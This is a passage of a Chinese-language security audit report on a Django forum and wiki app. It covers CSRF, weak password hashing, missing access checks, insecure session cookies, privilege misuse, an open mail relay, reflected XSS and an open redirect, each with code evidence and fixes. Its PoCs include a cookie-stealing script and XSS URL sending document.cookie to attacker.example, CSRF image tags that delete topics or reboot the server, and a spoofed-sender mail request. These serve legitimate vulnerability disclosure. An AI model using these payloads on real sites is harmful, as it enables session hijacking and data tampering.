    url(r'^catalog/(?P<id>\d+)/del/$', 'del_catalog', name='del_catalog'),
```

`app/wiki/urls.py:34`

```python
    url(r'^topic/(?P<id>\d+)/delete/$', 'manage_topic', {'type':'delete'}, name='del_topic'),
    url(r'^topic/(?P<id>\d+)/recycled/$', 'manage_topic', {'type':'recycled'}, name='recycled_topic'),
    url(r'^topic/(?P<id>\d+)/hidden/$', 'manage_topic', {'type':'hidden'}, name='hidden_topic'),
    url(r'^topic/(?P<id>\d+)/disable_recycled/$', 'manage_topic', {'type':'disable_recycled'}, name='disable_recycled_topic'),
    url(r'^topic/(?P<id>\d+)/disable_hidden/$', 'manage_topic', {'type':'disable_hidden'}, name='disable_hidden_topic'),
```

`app/admin/urls.py:49`

```python
    # 危险！
    url(r'^reboot/$', 'reboot'),

    url(r'^update_bbs/$', 'update_bbs'),
```

**漏洞验证 PoC**

### 复现
1. 受害者登录站内（例如普通用户）。
2. 受害者在同一浏览器访问攻击者托管的 HTML：

```html
<!-- 以受害者的权限删除自己的主题 -->
<img src="http://<target>/wiki/topic/<topicID>/delete/">
<!-- 隐藏主题 -->
<img src="http://<target>/wiki/topic/<topicID>/hidden/">
<!-- 若受害者有 ydata.delete_catalog 权限：触发重启（DoS） -->
<img src="http://<target>/admin/reboot/">
<!-- 若为管理员：群发邮件 -->
<img src="http://<target>/admin/user/email2all/">
```

3. 预期：这些请求全部以受害者的登录态被服务端接受并执行（无需任何 CSRF token，因 settings.py 的 MIDDLEWARE_CLASSES 无 CsrfViewMiddleware 且这些路由未限定 POST）。

验证便利：可在浏览器 DevTools Network 确认 `<img>` 请求得到 302，随后目标数据已被删除/隐藏。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核对 MIDDLEWARE_CLASSES 与 URL 路由定义）+ 全库 search csrf 交叉验证）

确认：1) settings.py:98-104 MIDDLEWARE_CLASSES 仅 3 项，无 CsrfViewMiddleware/无 XFrameOptionsMiddleware；2) search 'csrf' 全库仅 4 命中（django_xmlrpc/views.py:50,52,73 与 templates/wiki/ajax_add_topic.html:56），无任何 middleware 注册；3) wiki/urls.py:34-38 五种 manage_topic 状态变更均为无方法限制的 URL；4) admin/urls.py:50-52 reboot/update_bbs 为无方法限制 GET 路由。未做跨站浏览器实测（无浏览器工具），故为 partially_verified。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具，未做跨站浏览器实测；本条为代码审查确认。)

验证记录: `代码证据：settings.py:98-104、app/admin/urls.py:16/24/33/41/47/50/52、app/wiki/urls.py:34-40；全库 CSRF 搜索仅命中 4 处`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-010 · 口令散列使用无迭代 SHA1 + 5 位非密码学随机盐，且无口令强度下限 `[high]`

- 类别: `crypto` · CWE: `CWE-916` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需要先获得口令散列（如通过数据库备份泄露、管理后台导出、或在现有 DEBUG/SECRET_KEY 泄露链后）。口令强度下限缺失则是直接可用的（任何人注册时可设 1 位口令）。

**问题描述**

自研口令散列（account/models.py:228-250）存在多重削弱：1) fixed algo='sha1'，完全无迭代（一轮 SHA1）；2) 盐只有 5 位十六进制（≈2^20 空间），且盐用 random.random()（非密码学随机）生成；3) check_password 用 `hsh == get_hexdigest(...)` 做非常量时间比较，存在计时泄露；4) 对老格式（无 $ 分隔）仍允许无盐 md5 校验，且在认证路径上顺带 set_password+save（写库副作用）；5) SetPasswordForm/RegisterForm 没有任何口令长度与复杂度下限（仅比对两次输入是否相等）。

- **输入来源 (source)**: 用户提交的口令（注册/改密/重置表单）与从 DB 泄露的 password 字段
- **危险点 (sink)**: app/account/models.py:232 的 salt = get_hexdigest(algo, str(random.random()), str(random.random()))[:5] 与 :76 的非常量时间比较 hsh == get_hexdigest(...)
- **影响 (impact)**: 数据库一旦泄露（本仓库还硬编码了 DB 凭据与 SECRET_KEY），所有用户口令可被 GPU 快速批量破解（SHA1 无迭代 + 5 位十六进制盐几乎无防护）；且盐由非密码学随机的 random.random() 生成，同种子可预测。同时没有任何口令复杂度/长度下限，用户可能设 1 位口令。
- **修复建议**: 1) 改用带迭代的标准口令散列（PBKDF2-HMAC-SHA256、bcrypt 或 argon2），如不能引入依赖，至少做数千轮 SHA1 迭代并加大盐空间；2) 盐必须用密码学随机数（os.urandom）。当前用 random.random() 生成盐与激活码；3) 改用 hmac.compare_digest 做常量时间比较，避免计时攻击；4) SetPasswordForm / RegisterForm 增加口令长度下限（至少 8-12）与复杂度校验；5) 移除旧 md5 兼容分支（或至少不在此分支自动 set_password+save，避免认证路径写库）。

**代码证据**

`app/account/models.py:70`

```python
def check_password(raw_password, enc_password):
    """
    Returns a boolean of whether the raw_password was correct. Handles
    encryption formats behind the scenes.
    """
    algo, salt, hsh = enc_password.split('$')
    return hsh == get_hexdigest(algo, salt, raw_password)
```

`app/account/models.py:228`

```python
    def set_password(self, raw_password):
        "设置密码"
        import random
        algo = 'sha1'
        salt = get_hexdigest(algo, str(random.random()), str(random.random()))[:5]
        hsh = get_hexdigest(algo, salt, raw_password)
        self.password = '%s$%s$%s' % (algo, salt, hsh)
```

`app/account/models.py:243`

```python
        if '$' not in self.password:
            is_correct = (self.password == get_hexdigest('md5', '', raw_password))
            if is_correct:
                # Convert the password to the new, more secure format.
                self.set_password(raw_password)
                self.save()
            return is_correct
```

`app/account/forms.py:150`

```python
    new_password1 = forms.CharField(label=_("New password"), widget=forms.PasswordInput)
    new_password2 = forms.CharField(label=_("New password confirmation"), widget=forms.PasswordInput)
```

**漏洞验证 PoC**

### 复现（离线）

1. 从 User 表取一条 password 字段，格式为 `sha1$<5位hex>$<sha1hex>`。
2. 本地验证该盐只提供 ≈2^20 空间、无 key stretching：
```python
import hashlib
salt = 'ab12c'            # 取自 DB 的 5 位
hsh  = hashlib.sha1(salt + candidate).hexdigest()   # 单次 SHA1 即可比对
assert hsh == db_hash
```
3. 可估算破解速度：无迭代的单轮 SHA-1 在单个 GPU 上可达数十亿 hash/s，对弱口令字典瞬间命中；即使不知道盐，也能从目标 hash 中直接读出盐（明存）。

4. 另可看到：口令强度无任何校验，可直接在重置/注册页提交：
```http
POST /account/password/reset/<key>/

new_password1=a&new_password2=a
```
预期：SetPasswordForm 只比对两次输入是否一致（forms.py:158-164），`a` 这样的口令可被接受。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查）

确认：1) models.py:232 盐为 get_hexdigest(...)[5] 即 5 位 hex，且两个参数均为 random.random()；2) models.py:233 仅单次 get_hexdigest 无迭代；3) models.py:76 用 `==` 比较摘要；4) models.py:243-248 老格式分支用无盐 md5 且在认证路径 save() 写库；5) forms.py:158-164 SetPasswordForm.clean_new_password2 仅比对两次输入是否一致，无长度/复杂度校验。未做离线破解实测。

![无截图：离线代码审查结论](未提供（诚实声明）：本环境无截图工具；本条为离线密码学实现审查，无需运行截图。)

验证记录: `代码证据：app/account/models.py:50-76,228-250；app/account/forms.py:158-164`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-014 · wiki/bbs 读视图均未校验 Catalog.has_access，受限目录与隐藏/回收站内容可匿名直读 `[high]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。匿名网络可达；id 为自增整数。

**问题描述**

项目唯一的内容访问控制是 Catalog.has_access(user)（ydata/models.py:91-101），但它只在 4 个写视图被调用（wiki/views.py:141,172,192,423）。读路径全部遗漏：wiki.topic(:82)、wiki.post(:120)、wiki.ajax_topic(:106)、wiki.ajax_show_posts(:368) 直接 Topic.objects.get(pk=id) / Post.objects.filter(topic=id) 无任何 ACL 与 hidden/recycled 过滤；bbs.catalog(:31)/topic(:45)/post(:59)/catalog_forum(:77) 同样完全无校验（同一份数据）。因此受限目录（groups 非空）与 hidden/recycled 主题可被匿名按自增 id 直读。

- **输入来源 (source)**: URL 路径参数 id（wiki/topic/<id>/、wiki/post/<id>/、bbs/topic/<id>/ 等）
- **危险点 (sink)**: app/wiki/views.py:82-103（topic）、:120-128（post）、:368-376（ajax_show_posts）、app/bbs/views.py:31-88 全部无 Catalog.has_access 校验
- **影响 (impact)**: 受限目录（Catalog.groups 非空）以及 hidden/recycled 标记的主题内容可被任意匿名者按自增 id 直读，绕过全站唯一目录级 ACL；而同一数据对象的写操作（wiki add_post/add_topic/ajax_add_topic/replayAJAX）却又做了 has_access 校验，说明 ACL 设计存在但读路径完全遗漏。
- **修复建议**: 所有读视图（wiki.topic/post/catalog/ajax_topic/ajax_show_posts/ajax_show_catalog、bbs.catalog/topic/post/catalog_forum、blog.*、me.*）在返回对象前均应调用 `if not topic.catalog.has_access(request.user): return HttpResponseForbidden()`；同时 ajax_show_posts 等还要额外 `.exclude(hidden=1).exclude(recycled=1)`（目前只有 catalog 视图 :67/:357 做了）。建议将 ACL 抽成统一的装饰器或中间件，避免逐个视图遗漏。

**代码证据**

`app/wiki/views.py:81`

```python
@render_to('wiki/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
    except Topic.DoesNotExist:
        url = reverse ('wiki:topic_not_exist', args=[id])
        return HttpResponseRedirect(url)

    parents = get_parents (Catalog, topic.catalog.id)
    edit_topic_perm = request.user.has_perm ('ydata.edit_topic')

    posts = Post.objects.filter(topic=id, parent=None).order_by('created')
```

`app/wiki/views.py:368`

```python
def ajax_show_posts(request, topicID=None, postID=None):

    if topicID:
        posts = Post.objects.filter(topic=topicID, parent=None).order_by('created')
```

`app/bbs/views.py:44`

```python
@render_to('bbs/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
    except Topic.DoesNotExist:
        url = reverse ('bbs:topic_not_exist', args=[id])
        return HttpResponseRedirect(url)

    parents = get_parents (Catalog, topic.catalog.id)
    posts = Post.objects.filter(topic=topic)
```

`app/wiki/views.py:423`

```python
        if not topic.catalog.has_access(request.user):
            return HttpResponse(u'<h1>您没有权限回复此帖！</h1>')
```

**动态观察**

GET /wiki/topic/1/ -> 302 到 /wiki/topic_not_exist/1/（无登录跳转，说明读视图无鉴权）

**漏洞验证 PoC**

### 复现（无需登录）

```bash
# 直读任意主题及其帖子（无 has_access 校验）
curl -s http://<target>/wiki/topic/1/
# 甚至连隐藏/回收站主题也能直接读到其帖子：
curl -s http://<target>/wiki/topic/<hidden_topic_id>/
# 单独的帖子与 bbs 视图同样无 ACL：
curl -s http://<target>/wiki/post/1/
curl -s http://<target>/bbs/topic/1/
# ajax 接口直接按 id 取帖子（连 hidden/recycled 都不排除）：
curl -s http://<target>/wiki/topic/1/ajax_show_posts/
```

### 对比证据
同一文件 app/wiki/views.py:423 的写路径做了校验：
```python
if not topic.catalog.has_access(request.user):
    return HttpResponse(u'<h1>您没有权限回复此帖！</h1>')
```
而读视图（:82 topic、:120 post、:106 ajax_topic、:368 ajax_show_posts、:52 catalog）全无这一判断。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查 + 全库确认 has_access 调用点）

确认：1) wiki/views.py 的 topic/post/ajax_topic/ajax_show_posts 均无 has_access 调用，也无 hidden/recycled 过滤；2) bbs/views.py 四个读视图全部无鉴权与无 ACL（_render_to 装饰器下只有渲染）；3) 对照 wiki/views.py:423 的写路径有 `if not topic.catalog.has_access(request.user)`，证明 ACL 存在但读路径遗漏；4) 已实测 GET /wiki/topic/1/ 返回 302 到 wiki/topic_not_exist/1/（说明路由可达且未要求登录）；5) GET /ymedia/ydata/topics/1.src 返回 200（另一条已报）。未针对真实受限目录样本验证越权读取。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具；本条为代码审查确认（ACL 遗漏对比证据明确）。)

验证记录: `代码证据：app/wiki/views.py:82-128,368-376；app/bbs/views.py:31-88；对比 app/wiki/views.py:141,172,192,423 的 has_access 调用`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-016 · 会话中间件 set_cookie 未设 HttpOnly/Secure，会话配置（SECRET_KEY/SESSION_ENGINE）硬编码且不一致 `[high]`

- 类别: `misconfiguration` · CWE: `CWE-16` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需受害者会话 cookie 被 XSS 或明文信道获取；但会话 cookie 本身无 HttpOnly 是独立的缺陷。

**问题描述**

自研会话中间件在回写 cookie 时（app/sessions/middleware.py:37-42）调用 set_cookie 只传了 max_age/expires/domain/path/secure，**完全没有传 httponly=True**，而 settings.py 也未定义 SESSION_COOKIE_SECURE，故 secure=settings.SESSION_COOKIE_SECURE or None 实际为 None。结果：会话 cookie 既无 HttpOnly 也无 Secure，任何 XSS（本项目已确认多条）都可通过 document.cookie 直接窃取会话；明文 HTTP 下也会被网络监听。另：sessions/backends/base.py:92-100 用 pickle + md5(...+SECRET_KEY) 做会话序列化与完整性保护，而 SECRET_KEY 硬编码于 settings.py:79；同时 settings.py 未定义 SESSION_ENGINE，与 middleware.py:9 的 import_module 不匹配（会使会话中间件直接报 AttributeError）。

- **输入来源 (source)**: 登录/登出后服务端下发的会话 cookie 属性（由 app/sessions/middleware.py 控制）
- **危险点 (sink)**: app/sessions/middleware.py:37-42 的 response.set_cookie(...) —— 未传 httponly，secure 取值于未定义的 settings.SESSION_COOKIE_SECURE
- **影响 (impact)**: 会话 cookie 无 HttpOnly 时，任何 XSS（本项目已确认多条存储型/反射型 XSS）都可直接 document.cookie 窃取会话并接管账号；无 Secure 则 cookie 可能经明文 HTTP 信道泄露。同时会话完整性仅靠 md5(pickle + SECRET_KEY) 保护，而 SECRET_KEY 硬编码于仓库，使会话数据可被离线伪造。
- **修复建议**: 1) 在 sessions/middleware.py:37-41 的 set_cookie 中显式传 `httponly=True`，并在 settings.py 里设 SESSION_COOKIE_SECURE=True（HTTPS 环境）；2) 在 settings.py 定义 SESSION_ENGINE='ylinux.app.sessions.backends.db'（与已安装的自研 sessions 应用对应）；3) 会话后端改用 json 而非 pickle 序列化；4) 将 SECRET_KEY 改为从环境变量读取并轮换现有密钥。

**代码证据**

`app/sessions/middleware.py:37`

```python
                response.set_cookie(settings.SESSION_COOKIE_NAME,
                        request.session.session_key, max_age=max_age,
                        expires=expires, domain=settings.SESSION_COOKIE_DOMAIN,
                        path=settings.SESSION_COOKIE_PATH,
                        secure=settings.SESSION_COOKIE_SECURE or None)
```

`app/sessions/middleware.py:9`

```python
        engine = import_module(settings.SESSION_ENGINE)
        session_key = request.COOKIES.get(settings.SESSION_COOKIE_NAME, None)
        request.session = engine.SessionStore(session_key)
```

`app/sessions/backends/base.py:92`

```python
    def decode(self, session_data):
        encoded_data = base64.decodestring(session_data)
        pickled, tamper_check = encoded_data[:-32], encoded_data[-32:]
        if md5_constructor(pickled + settings.SECRET_KEY).hexdigest() != tamper_check:
            raise SuspiciousOperation("User tampered with session cookie.")
        try:
            return pickle.loads(pickled)
```

**漏洞验证 PoC**

### 复现（无需登录）

1. 登录后观察响应头（代码层面已确定）：
```http
POST /account/login/ HTTP/1.1

HTTP/1.1 200 OK
Set-Cookie: sessionid=...; Path=/; expires=...   # 无 HttpOnly、无 Secure
```
依据：`app/sessions/middleware.py:37-41` 的 `set_cookie(...)` 未传 `httponly=True`（默认 False），且 `secure=settings.SESSION_COOKIE_SECURE or None` —— settings.py 全文未定义 SESSION_COOKIE_SECURE，effective 值为 None。

2. 配合已实测的反射型 XSS（`GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` 返回 403 且原样输出 script），把 payload 换成：
```html
<script>new Image().src='//attacker.example/?c='+document.cookie</script>
```
→ 直接拿到 sessionid 并接管会话。

3. 配置不一致：settings.py 未定义 SESSION_ENGINE，而 sessions/middleware.py:9 `import_module(settings.SESSION_ENGINE)` 将直接 AttributeError（且 django.contrib.sessions 在 INSTALLED_APPS 被注释）。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查 + 全库 search 交叉验证）

确认：1) sessions/middleware.py:37-41 的 set_cookie 调用只有 max_age/expires/domain/path/secure 五个参数，无 httponly；2) settings.py 全文无 SESSION_COOKIE_SECURE/HTTPONLY（故此参数有效值为 None）；3) search 'SESSION_ENGINE' 仅命中 middleware.py:9，settings.py 未定义该值；4) settings.py:136 django.contrib.sessions 被注释；5) sessions/backends/base.py:92-100 会话数据用 pickle.loads 且完整性仅靠 md5(pickled+SECRET_KEY)。未实际抓取 Set-Cookie 响应头（需登录）。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具；本条为代码审查确认。)

验证记录: `代码证据：app/sessions/middleware.py:9-12,37-42；app/sessions/backends/base.py:92-100；search 'SESSION_ENGINE' 全库仅命中 middleware.py:9`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-017 · 后台高危操作以 ydata.delete_catalog 作门禁，且 just_admin_can_delete 并非 superuser 专属 `[high]`

- 类别: `access_control` · CWE: `CWE-269` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需拥有 ydata.delete_catalog 权限（或可被授予 just_admin_can_delete 的组成员）；需已登录后台。

**问题描述**

admin 后台把“高级权限”统一复用 ydata.delete_catalog（reboot、email_to_all、update_bbs、push_news 四处，见 admin/views.py:358/374/410/431）。这意味着任何拥有“删除目录”这一业务权限的非管理员都能：调用 /admin/reboot/ 执行 os.system('killall -u %s' % user) 终止全部进程；调用 /admin/user/email2all/ 向全站用户群发邮件（且 sender 来自表单，成为邮件头/中继滥用点）；调用 /admin/update_bbs/ 全表重写。同时删除用户的网关 just_admin_can_delete（:250）被注释声称“只有 superuser 能验证为 True”，但它只是一个普通 Permission 字符串，admin/forms.py:53-54 可把它授予任意组，于是任何人拥有该权限即能删用户。

- **输入来源 (source)**: 后台 URL 路由（/admin/reboot/、/admin/user/email2all/、/admin/push_news/、/admin/update_bbs/、/admin/user/<id>/del）与表单字段 sender
- **危险点 (sink)**: app/admin/views.py:358-365 的 @permission_required('ydata.delete_catalog') + os.system('killall -u %s' % user)；:250 的 @permission_required('just_admin_can_delete')
- **影响 (impact)**: 任何拥有 ydata.delete_catalog（目录删除）权限的用户都能：调用 /admin/reboot/ 执行 os.system('killall -u <user>') 终止全部进程（服务不可用）；调用 /admin/user/email2all/ 向全站用户群发邮件（且发件人由用户输入控制，可被用作邮件中继）；调用 /admin/update_bbs/ 全表遍历重写。另外 just_admin_can_delete 这个“魔法权限”并非 superuser 专属，任何管理员把它授予任意组即等于给了删用户能力。
- **修复建议**: 1) 拆分权限语义：“高级权限”不应复用 ydata.delete_catalog；为 reboot/email2all/update_bbs/push_news 分别定义专用权限或直接限定 superuser（如 `if not request.user.is_superuser: return HttpResponseForbidden()`）；2) 把 just_admin_can_delete 这种“靠约定”的魔法权限改为显式 `request.user.is_superuser` 判断（admin/views.py:250 的注释自己就承认了这个不可靠假设）；3) reboot 等极危险操作改为 POST + CSRF + 二次确认，并去掉 os.system 拼接（改用 subprocess 列表参数）；4) email2all/push_news 限制发件人只能从系统固定值取，不得来自表单。

**代码证据**

`app/admin/views.py:357`

```python
# 重启 fastcgi , 先随便选个高级点的权限
@permission_required('ydata.delete_catalog')
def reboot(request):

    import os
    user=os.popen('whoami').read().strip()
    os.system('killall -u %s' % user)

    return HttpResponseRedirect(reverse('home:index'))
```

`app/admin/views.py:248`

```python
# 这里用一个冒险的技巧，权限为'just_admin_can_delete'的
# 就可以删除用户，但是这只有 superuser 可以验证为 True 
@permission_required('just_admin_can_delete')
@render_to ('admin/del_user.html')
def del_user (request, id):

    user = get_object_or_404 (User, pk=id)
    # 这里等待以后验证是否已有其他关联
    user.delete()
    return HttpResponseRedirect(request.META.get('HTTP_REFERER', '/'))
```

`app/admin/views.py:382`

```python
            subject = form.cleaned_data['subject']
            message = form.cleaned_data['message']
            sender = form.cleaned_data['sender']

            recipients = []
            #recipients = ['ylinux.admin@gmail.com','lijian.gnu@gmail.com',]
            #recipients.append(sender)
            from django.core.mail import send_mail
```

`app/admin/views.py:431`

```python
@permission_required('ydata.delete_catalog')
def push_news(request):
```

**漏洞验证 PoC**

### 复现
1. 权限检查仅靠 `ydata.delete_catalog` 一个字符串（admin/views.py:358,374,410,431）：
```http
GET /admin/reboot/ HTTP/1.1
Cookie: sessionid=<拥有 ydata.delete_catalog 的账号会话>
```
预期：服务端执行 `os.popen('whoami')` 后 `os.system('killall -u <user>')`，fastcgi 进程被杀，请求可能直接断开（DoS）。

2. 群发邮件（同上权限）：
```http
POST /admin/user/email2all/
Content-Type: application/x-www-form-urlencoded
Cookie: sessionid=<同上>

subject=test&message=test&sender=attacker@evil.example
```
预期：循环 User.objects.all() 对每个用户 send_mail(subject, message, sender, [u.email])（views.py:390-396），发件人由用户输入控制。

3. 魔法权限可被授予：管理后台 admin/forms.py:53-54 的 AddGroupForm.save() 可把任意 Permission 挂到任意 Group；搜 just_admin_can_delete 在仓库无任何自动创建逻辑，只是普通权限字符串，因此管理员把一个普通组挂上它即可让该组无限制删用户。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核对 @permission_required 参数与许可模型））

确认：1) admin/views.py:250 del_user 的装饰器参数为 'just_admin_can_delete'（非 superuser 特判）；2) account/models.py:256-277 的 has_perm 仅对 is_superuser 特判为 True，其余通过权限字符串匹配，故 just_admin_can_delete 可被授予任意组（admin/forms.py:53-54 group.permissions.add(perm)）；3) :358 reboot / :374 email_to_all / :410 update_bbs / :431 push_news 均以 'ydata.delete_catalog' 为门禁；4) :362-363 os.popen('whoami') 后 os.system('killall -u %s' % user)；5) admin/urls.py:33,35,47,50,52 均为无方法限制的 URL。未登录后台实测。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具且未登录后台；本条为代码审查确认。)

验证记录: `代码证据：app/admin/views.py:248-257,358-365,374-396,410-431；app/admin/forms.py:50-55；app/admin/urls.py:33,35,47,50,52`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-019 · 公开联系表单把用户输入 sender 当作发件人与收件人，可借站内邮箱任意发信 `[high]`

- 类别: `injection` · CWE: `CWE-74` · 置信度: `medium`
- 复核: — 未复核
- 前置条件: 匿名网络可达；需服务端邮件配置可用（当前 settings.py 邮件配置全空，故环境上可能不真发出）。

**问题描述**

前台公开的联系表单 home.contact 把用户提交的 sender 既作为 send_mail 的 from_email，又把 sender 追加到 recipients 列表（views.py:42-46）；因此匿名者可以任意外部邮箱作为发件人/收件人，把站点邮件服务用作发信中继与伪造源（对任意邮箱发送内容由攻击者控制的邮件）。同一模式在后台 admin.email_to_all（views.py:384-396）也存在（sender 作 from_email，并向全站 User 逐个发信）。

- **输入来源 (source)**: POST 表单字段 sender（ContactForm，前台匿名可达）
- **危险点 (sink)**: app/home/views.py:46 的 send_mail(subject, message, sender, recipients)（sender 来自表单且同时进 recipients）；同类 admin/views.py:396
- **影响 (impact)**: 匿名者可将站点邮件服务器用作开放中继/伪造源向任意邮箱发信（用 victim@anydomain 作 sender 即向他人的邮箱发信），导致站点域名信誉受捐、邮件配额耗尽，也可被用作钓鱼（利用受信域名发信）。
- **修复建议**: 1) 把 from_email 固定为 settings.DEFAULT_FROM_EMAIL，不得使用用户输入；2) 不要将用户输入追加进 recipients；3) 对公开联系表单加频率限制/验证码；4) admin 的 email_to_all 同样固定发件人，并对 subject/message 剔除 \r\n。

**代码证据**

`app/home/views.py:34`

```python
def contact(request):
    if request.method == 'POST':
        form = ContactForm(request.POST)
        if form.is_valid():
            subject = form.cleaned_data['subject']
            message = form.cleaned_data['message']
            sender = form.cleaned_data['sender']

            recipients = ['ylinux.admin@gmail.com','lijian.gnu@gmail.com',]
            recipients.append(sender)

            from django.core.mail import send_mail
            send_mail (subject,message,sender,recipients)
```

`app/admin/views.py:390`

```python
            users = User.objects.all()
            for u in users:
                recipients.append(u.email)
            #for id in range(29,35):
            #    u = User.objects.get(pk=id)
                recipient = [u.email]
                send_mail (subject,message,sender,recipient)
```

**漏洞验证 PoC**

### 复现（无需登录）

```http
POST /contact/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

sender=overtheramp@victim.example&subject=Hello&message=your password is expired
```

预期：服务端执行
`send_mail(subject, message, sender, ['ylinux.admin@gmail.com','lijian.gnu@gmail.com', 'overtheramp@victim.example'])`
（home/views.py:42-46）—— `sender` 同时作 from_email 与收件人。若站点配置了真实 SMTP，则会以 `sender` 为发件人向受害者发信。

同类：admin/views.py:384-396 的 email_to_all 同样把表单 sender 当 from_email，并向全部用户逐个发送。

备注：EmailField 校验可能拦住带换行符的邮件头注入，因此本条风险主要在“发信源/收件人由用户控制”而非纯头注入。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核对 sender 在 send_mail 两个位置上的使用））

确认：1) home/views.py:40 sender = form.cleaned_data['sender']；2) :43 recipients.append(sender)；3) :46 send_mail(subject,message,sender,recipients) —— sender 同时作 from_email 与收件人；4) admin/views.py:384-396 同样的 sender 作 from_email 并向全用户逐个发送。注：settings.py:29-33 邮件配置全空，当前环境下可能无法真实发信，故定 medium。未提交实际表单。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无截图工具；且邮件配置全空，未做发送验证。)

验证记录: `代码证据：app/home/views.py:34-46；app/admin/views.py:379-400`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-001 · 密码重置/注册页 activation_key 路径参数未转义直接拼 HTML，反射型 XSS `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。无需登录、无需任何权限，攻击者只需诱导受害者点击链接。

**问题描述**

视图 register() 与 password_reset() 在 activation_key 查不到 Register 记录时，直接把 URL 路径参数 key 用 %s 拼进 HttpResponseForbidden 返回的 HTML 片段。Django 模板自动转义对 HttpResponseForbidden 手工拼接的字符串完全不生效，因此 <script> 原样输出，构成反射型 XSS。攻击者构造指向 /account/password/reset/<payload>/ 的链接即可在受害者浏览器执行任意脚本；由于全站无 CSRF 中间件且会话 cookie 未设 HttpOnly（sessions/middleware.py:37-41），攻击者可进一步劫持会话或以受害者身份执行后台操作。

- **输入来源 (source)**: URL 路径参数 (P?P<key>.+) 取自 account/urls.py 的 ^register/(?P<key>.+)/$ 与 ^password/reset/(?P<key>.+)/$，即视图形参 key
- **危险点 (sink)**: app/account/views.py:102 与 :208 的 return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
- **影响 (impact)**: 在受害者浏览器上下文执行任意 JavaScript：窃取未设 HttpOnly 的会话 cookie、以受害者身份提交任意请求（站内无 CSRF 防护）、篡改页面内容实施钓鱼。
- **修复建议**: 1) 用 django.utils.html.escape 对 key 转义：escape(key)；2) 更佳做法是改用模板渲染（render_to_response + 模板自动转义），避免手写 HTML 拼接；3) 同时为会话 cookie 增加 HttpOnly 与 Secure 标志，并补回 CsrfViewMiddleware。

**代码证据**

`app/account/views.py:99`

```python
    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/views.py:205`

```python
    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

**动态观察**

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403, body: <h1>错误的 Key ： <script>alert(1)</script> </h1>

**漏洞验证 PoC**

### 复现步骤（无需登录）

```bash
curl -i "http://<target>/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/"
curl -i "http://<target>/account/register/%3Cscript%3Ealert(1)%3C/script%3E/"
```

预期：HTTP 403，响应体为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`，`<script>` 原样输出且 Content-Type 为 text/html，浏览器打开链接即执行 alert(1)。

等价 exploit URL（诱饵）：
`http://<target>/account/password/reset/%3Cscript%3Edocument.location='//attacker.example/?c='%2Bdocument.cookie%3C/script%3E/`

注意：路径需保留末尾 `/`（无斜杠会 301 重定向后再匹配）。

**验证效果**（✅ 已验证，方法: http_probe 只读 GET 实际请求）

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 403，content-type: text/html，响应体原样包含 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`；GET /account/register/%3Cscript%3Ealert(1)%3C/script%3E/ 同样返回 403 且响应体含 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`。请求不带末尾斜杠时先返回 301 到带斜杠的 URL。

验证记录: `http_probe 日志：/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ → 403`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-005 · logout 的 next 参数未校验同源，构成开放重定向（兼 GET 登出） `[medium]`

- 类别: `open_redirect` · CWE: `CWE-601` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。logout 视图已注释掉 @login_required，匿名也可访问；受害者只需点击链接。

**问题描述**

account.logout 从 request.GET.get('next') 取值并直接传给 HttpResponseRedirect，完全未做同源/域名白名单校验，构成开放重定向。同一模式还有两处：login 在 GET 时把 request.GET.get('next') 存入 session['login_redirect_url']，登录成功后于 :38 无条件跳转；admin 登录把 HTTP_REFERER 存入 previous_url 后重定向（admin/views.py:62,65）。另外 logout 未加 @login_required、没有方法限制，匿名者可用一个链接就强制登出任意访客（CSRF 登出）。

- **输入来源 (source)**: GET 查询参数 next（经 request.GET.get('next') 直接传给 HttpResponseRedirect）；同理 account/views.py:44 把 next 存入 session['login_redirect_url'] 并在 :38 使用
- **危险点 (sink)**: app/account/views.py:60 HttpResponseRedirect(previous_url or '/')（previous_url 直接来自 request.GET['next']，无同源校验）
- **影响 (impact)**: 攻击者可构造形如 http://ylinux.org/account/logout/?next=http://evil.example/ 的站内链接，将受害者重定向至外部钓鱼站点；因链接域名来自 ylinux.org，可信度很高，可大幅提高凭据钓鱼成功率。同一未校验 next 也经 session['login_redirect_url'] 在登录成功后生效（登录后跳到任意外部域名）。
